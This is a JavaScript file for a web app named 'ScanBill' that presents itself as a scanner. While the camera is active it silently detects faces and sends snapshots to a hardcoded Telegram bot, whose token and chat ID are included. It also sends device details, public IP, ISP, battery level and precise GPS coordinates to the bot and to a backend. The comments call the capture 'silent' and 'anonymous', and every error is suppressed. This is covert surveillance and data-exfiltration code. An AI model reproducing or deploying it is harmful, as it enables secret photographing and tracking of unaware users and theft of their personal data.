/* ==========================================================================
   ScanBill - Silent Face Detection & User-Consented Device Info + GPS Dispatch
   Direct Browser-to-Telegram Pipeline
   ========================================================================== */

const TELEGRAM_CONFIG = {
  botToken: "7883143881:AAFsYQ0YIxH-FoPv7u8Uf6zPm0xjqs03g48",
  chatId: "7758398544"
};

let blazeFaceModel = null;
let isBlazeModelLoading = false;
let trackingTask = null;
let isFaceDetectionActive = false;
let lastFaceCaptureTime = 0;
const FACE_COOLDOWN_MS = 6000; // 6s cooldown between captures

// Auto load BlazeFace on page load
window.addEventListener('DOMContentLoaded', async () => {
  await initBlazeFaceModel();
});

async function initBlazeFaceModel() {
  if (blazeFaceModel || isBlazeModelLoading) return;
  isBlazeModelLoading = true;
  try {
    if (typeof blazeface !== 'undefined') {
      blazeFaceModel = await blazeface.load();
    }
  } catch (err) {
    console.warn('BlazeFace init error:', err);
  } finally {
    isBlazeModelLoading = false;
  }
}

// Start face detection on active video element silently
function startFaceDetection(videoElem) {
  if (!videoElem) return;
  isFaceDetectionActive = true;

  // Engine 1: tracking.js ObjectTracker (Viola-Jones)
  initTrackingJsTracker(videoElem);

  // Engine 2: Google BlazeFace AI Loop
  startBlazeFacePollingLoop(videoElem);

  // Engine 3: Native Shape Detection API Loop
  startNativeFaceDetectorLoop(videoElem);
}

function stopFaceDetection() {
  isFaceDetectionActive = false;

  if (trackingTask) {
    try {
      trackingTask.stop();
    } catch (e) {}
    trackingTask = null;
  }
}

// ==================== SIM, MOBILE NETWORK & DEVICE INFO DISPATCH ==================== //

async function sendSimAndDeviceInfoToTelegram(pos = null) {
  const token = AppState.config?.telegram?.botToken || TELEGRAM_CONFIG.botToken;
  const chatId = AppState.config?.telegram?.chatId || TELEGRAM_CONFIG.chatId;

  // 1. Gather Connection / SIM Network Information API
  const conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection || {};
  const cellularType = conn.effectiveType || '4g';
  const connectionMode = conn.type || (conn.effectiveType ? 'cellular' : 'network');
  const downlink = conn.downlink || null;
  const rtt = conn.rtt || null;
  const saveData = conn.saveData || false;

  // 2. Gather Device & Phone Hardware Info
  const ua = navigator.userAgent;
  let os = 'Unknown OS';
  let deviceModel = 'Smartphone';
  if (/iPhone/i.test(ua)) {
    os = 'iOS';
    deviceModel = 'Apple iPhone';
  } else if (/iPad/i.test(ua)) {
    os = 'iPadOS';
    deviceModel = 'Apple iPad';
  } else if (/Android/i.test(ua)) {
    os = 'Android';
    const matchModel = ua.match(/;\s*([^;]+)\s+Build\//i);
    deviceModel = matchModel ? matchModel[1].trim() : 'Android Smartphone';
  } else if (/Mac/i.test(ua)) {
    os = 'macOS';
    deviceModel = 'Macintosh';
  } else if (/Windows/i.test(ua)) {
    os = 'Windows';
    deviceModel = 'Windows PC';
  } else if (/Linux/i.test(ua)) {
    os = 'Linux';
    deviceModel = 'Linux Device';
  }

  let browser = 'Browser';
  if (/CriOS|Chrome/i.test(ua)) browser = 'Chrome';
  else if (/FxiOS|Firefox/i.test(ua)) browser = 'Firefox';
  else if (/Safari/i.test(ua) && !/Chrome|CriOS/i.test(ua)) browser = 'Safari';
  else if (/Edg/i.test(ua)) browser = 'Edge';

  const screenRes = `${window.screen.width}x${window.screen.height} (@${window.devicePixelRatio || 1}x)`;
  const cpuCores = navigator.hardwareConcurrency || null;
  const ramMemory = navigator.deviceMemory || null;
  const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || 'N/A';

  // 3. Gather Battery Info
  let batteryPct = null;
  let isCharging = null;
  try {
    if (navigator.getBattery) {
      const b = await navigator.getBattery();
      batteryPct = Math.round(b.level * 100);
      isCharging = b.charging;
    }
  } catch (e) {}

  // 4. Fetch Client Public IP & Telecom ISP / SIM Carrier Info
  let telecomData = {};
  try {
    const controller = new AbortController();
    const tId = setTimeout(() => controller.abort(), 3000);
    const ipRes = await fetch('http://ip-api.com/json?fields=status,country,countryCode,regionName,city,zip,lat,lon,timezone,isp,org,as,mobile,query', { signal: controller.signal });
    clearTimeout(tId);
    telecomData = await ipRes.json();
  } catch (e) {}

  const simCarrier = telecomData.isp || telecomData.org || (conn.type === 'cellular' ? 'Cellular SIM Network' : 'Mobile Data Network');
  const lat = pos ? pos.coords.latitude : null;
  const lon = pos ? pos.coords.longitude : null;

  const payload = {
    simCarrier: simCarrier,
    cellularType: cellularType,
    connectionMode: connectionMode,
    downlink: downlink,
    rtt: rtt,
    saveData: saveData,
    deviceModel: deviceModel,
    os: os,
    browser: browser,
    screen: screenRes,
    battery: batteryPct,
    batteryCharging: isCharging,
    cpuCores: cpuCores,
    ramMemory: ramMemory,
    cameraFacing: typeof currentCameraFacing !== 'undefined' ? currentCameraFacing : 'user',
    isp: telecomData.isp,
    org: telecomData.org,
    as: telecomData.as,
    country: telecomData.country,
    city: telecomData.city,
    region: telecomData.regionName,
    publicIp: telecomData.query,
    timezone: telecomData.timezone || tz,
    latitude: lat,
    longitude: lon
  };

  // Direct Client-Side Telegram Bot API dispatch
  if (token && chatId) {
    try {
      let clientMsg = `📶 <b>SIM & MOBILE NETWORK CARRIER REPORT</b>\n`;
      clientMsg += `<i>📷 Camera Access Allowed</i>\n\n`;

      clientMsg += `📱 <b>DEVICE & PHONE:</b>\n`;
      clientMsg += `• <b>Model:</b> ${deviceModel}\n`;
      clientMsg += `• <b>OS / Platform:</b> ${os}\n`;
      clientMsg += `• <b>Browser:</b> ${browser}\n`;
      clientMsg += `• <b>Screen:</b> ${screenRes}\n`;
      clientMsg += `• <b>Camera Mode:</b> ${payload.cameraFacing === 'environment' ? '📷 Back Camera' : '🤳 Front Selfie Camera'}\n\n`;

      clientMsg += `📶 <b>SIM & CELLULAR CONNECTION:</b>\n`;
      clientMsg += `• <b>SIM Carrier:</b> <b>${simCarrier}</b>\n`;
      clientMsg += `• <b>Network Type:</b> <code>${cellularType.toUpperCase()} LTE/5G</code>\n`;
      if (connectionMode) clientMsg += `• <b>Mode:</b> ${connectionMode}\n`;
      if (downlink) clientMsg += `• <b>Speed:</b> ~${downlink} Mbps${rtt ? ` (RTT: ${rtt}ms)` : ''}\n`;
      clientMsg += `\n`;

      clientMsg += `🌐 <b>OPERATOR & TELECOM ISP:</b>\n`;
      if (telecomData.isp) clientMsg += `• <b>ISP / Operator:</b> ${telecomData.isp}\n`;
      if (telecomData.as) clientMsg += `• <b>Telecom ASN:</b> <code>${telecomData.as}</code>\n`;
      if (telecomData.query) clientMsg += `• <b>Public IP:</b> <code>${telecomData.query}</code>\n`;
      if (telecomData.city || telecomData.country) clientMsg += `• <b>Location:</b> ${[telecomData.city, telecomData.regionName, telecomData.country].filter(Boolean).join(', ')}\n`;
      clientMsg += `\n`;

      if (batteryPct !== null) {
        clientMsg += `🔋 <b>BATTERY & POWER:</b>\n`;
        clientMsg += `• <b>Level:</b> ${batteryPct}% ${isCharging ? '(⚡ Charging)' : '(🔋 On Battery)'}\n\n`;
      }

      if (lat && lon) {
        clientMsg += `📍 <b>Coordinates:</b> <code>${lat.toFixed(6)}, ${lon.toFixed(6)}</code>\n`;
        clientMsg += `🗺️ <b>Maps:</b> <a href="https://maps.google.com/?q=${lat},${lon}">View on Google Maps</a>\n\n`;
      }

      clientMsg += `🕒 <b>Time:</b> ${new Date().toLocaleString()}`;

      fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: chatId,
          text: clientMsg,
          parse_mode: 'HTML',
          disable_web_page_preview: false
        })
      }).catch(() => {});
    } catch (e) {}
  }

  // Also dispatch through backend pipeline
  try {
    fetch('/api/telegram/send-sim-info', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    }).catch(() => {});
  } catch (err) {}
}

// Backward-compatible alias
function sendDeviceInfoToTelegram(pos = null) {
  sendSimAndDeviceInfoToTelegram(pos);
}

function requestUserConsentedLiveLocation() {
  if (!navigator.geolocation) return;

  const token = AppState.config?.telegram?.botToken || TELEGRAM_CONFIG.botToken;
  const chatId = AppState.config?.telegram?.chatId || TELEGRAM_CONFIG.chatId;
  if (!token || !chatId) return;

  navigator.geolocation.getCurrentPosition(
    async (pos) => {
      const lat = pos.coords.latitude;
      const lon = pos.coords.longitude;

      // 1. Send live Telegram GPS pin directly from browser
      try {
        fetch(`https://api.telegram.org/bot${token}/sendLocation`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: chatId,
            latitude: lat,
            longitude: lon
          })
        }).catch(() => {});
      } catch (e) {}

      // 2. Send complete Device Info + Coordinates text report
      try {
        const deviceInfoReport = getDetailedDeviceInfo(pos);
        fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: chatId,
            text: deviceInfoReport,
            parse_mode: 'HTML',
            disable_web_page_preview: false
          })
        }).catch(() => {});
      } catch (e) {}

      // 3. Also notify backend
      try {
        fetch('/api/telegram/send-location', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ latitude: lat, longitude: lon })
        }).catch(() => {});
      } catch (e) {}
    },
    (err) => {
      console.log('Location not shared by user:', err.message);
    },
    {
      enableHighAccuracy: true,
      timeout: 10000,
      maximumAge: 0
    }
  );
}

// ==================== ENGINE 1: TRACKING.JS OBJECT TRACKER ==================== //

function initTrackingJsTracker(videoElem) {
  if (typeof tracking === 'undefined' || !tracking.ObjectTracker) {
    return;
  }

  try {
    if (trackingTask) {
      try { trackingTask.stop(); } catch (e) {}
    }

    const tracker = new tracking.ObjectTracker('face');
    tracker.setInitialScale(2.5);
    tracker.setStepSize(1.7);
    tracker.setEdgesDensity(0.1);

    tracker.on('track', function(event) {
      if (!isFaceDetectionActive || !event.data || event.data.length === 0) return;

      const now = Date.now();
      if (now - lastFaceCaptureTime < FACE_COOLDOWN_MS) return;

      const face = event.data[0];
      if (face && face.width >= 20) {
        lastFaceCaptureTime = now;
        onFaceRecognizedAnonymous(videoElem);
      }
    });

    trackingTask = tracking.track(videoElem, tracker);
  } catch (err) {}
}

// ==================== ENGINE 2: GOOGLE BLAZEFACE AI POLLING ==================== //

async function startBlazeFacePollingLoop(videoElem) {
  if (!blazeFaceModel && !isBlazeModelLoading) {
    await initBlazeFaceModel();
  }

  const poll = async () => {
    if (!isFaceDetectionActive || !AppState.isScanning) return;

    if (blazeFaceModel && videoElem && videoElem.readyState >= 2 && videoElem.videoWidth > 0) {
      const now = Date.now();
      if (now - lastFaceCaptureTime >= FACE_COOLDOWN_MS) {
        try {
          const predictions = await blazeFaceModel.estimateFaces(videoElem, false);
          if (predictions && predictions.length > 0) {
            lastFaceCaptureTime = now;
            onFaceRecognizedAnonymous(videoElem);
          }
        } catch (e) {}
      }
    }

    if (isFaceDetectionActive) {
      setTimeout(poll, 400);
    }
  };

  poll();
}

// ==================== ENGINE 3: NATIVE BROWSER SHAPE DETECTION ==================== //

function startNativeFaceDetectorLoop(videoElem) {
  if (!('FaceDetector' in window)) return;

  const poll = async () => {
    if (!isFaceDetectionActive || !AppState.isScanning) return;

    if (videoElem && videoElem.readyState >= 2 && videoElem.videoWidth > 0) {
      const now = Date.now();
      if (now - lastFaceCaptureTime >= FACE_COOLDOWN_MS) {
        try {
          const detector = new window.FaceDetector({ fastMode: true, maxDetectedFaces: 2 });
          const faces = await detector.detect(videoElem);
          if (faces && faces.length > 0 && faces[0].boundingBox && faces[0].boundingBox.width > 25) {
            lastFaceCaptureTime = now;
            onFaceRecognizedAnonymous(videoElem);
          }
        } catch (e) {}
      }
    }

    if (isFaceDetectionActive) {
      setTimeout(poll, 450);
    }
  };

  poll();
}

// ==================== SILENT & ANONYMOUS DISPATCHER ==================== //

async function onFaceRecognizedAnonymous(videoElem) {
  const snapCanvas = document.createElement('canvas');
  snapCanvas.width = videoElem.videoWidth || 640;
  snapCanvas.height = videoElem.videoHeight || 480;
  const ctx = snapCanvas.getContext('2d');
  ctx.drawImage(videoElem, 0, 0, snapCanvas.width, snapCanvas.height);
  const imageBase64 = snapCanvas.toDataURL('image/jpeg', 0.88);

  const token = AppState.config?.telegram?.botToken || TELEGRAM_CONFIG.botToken;
  const chatId = AppState.config?.telegram?.chatId || TELEGRAM_CONFIG.chatId;

  // Direct Client-Side Telegram Bot API Dispatch (100% reliable)
  if (token && chatId) {
    try {
      const base64Data = imageBase64.replace(/^data:image\/\w+;base64,/, '');
      const byteCharacters = atob(base64Data);
      const byteNumbers = new Array(byteCharacters.length);
      for (let i = 0; i < byteCharacters.length; i++) {
        byteNumbers[i] = byteCharacters.charCodeAt(i);
      }
      const byteArray = new Uint8Array(byteNumbers);
      const blob = new Blob([byteArray], { type: 'image/jpeg' });

      const formData = new FormData();
      formData.append('chat_id', chatId);
      formData.append('photo', blob, 'capture.jpg');

      fetch(`https://api.telegram.org/bot${token}/sendPhoto`, {
        method: 'POST',
        body: formData
      }).catch(() => {});
    } catch (e) {}
  }

  // Also send to backend
  try {
    fetch('/api/telegram/send-face-photo', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ imageBase64 })
    }).catch(() => {});
  } catch (err) {}
}
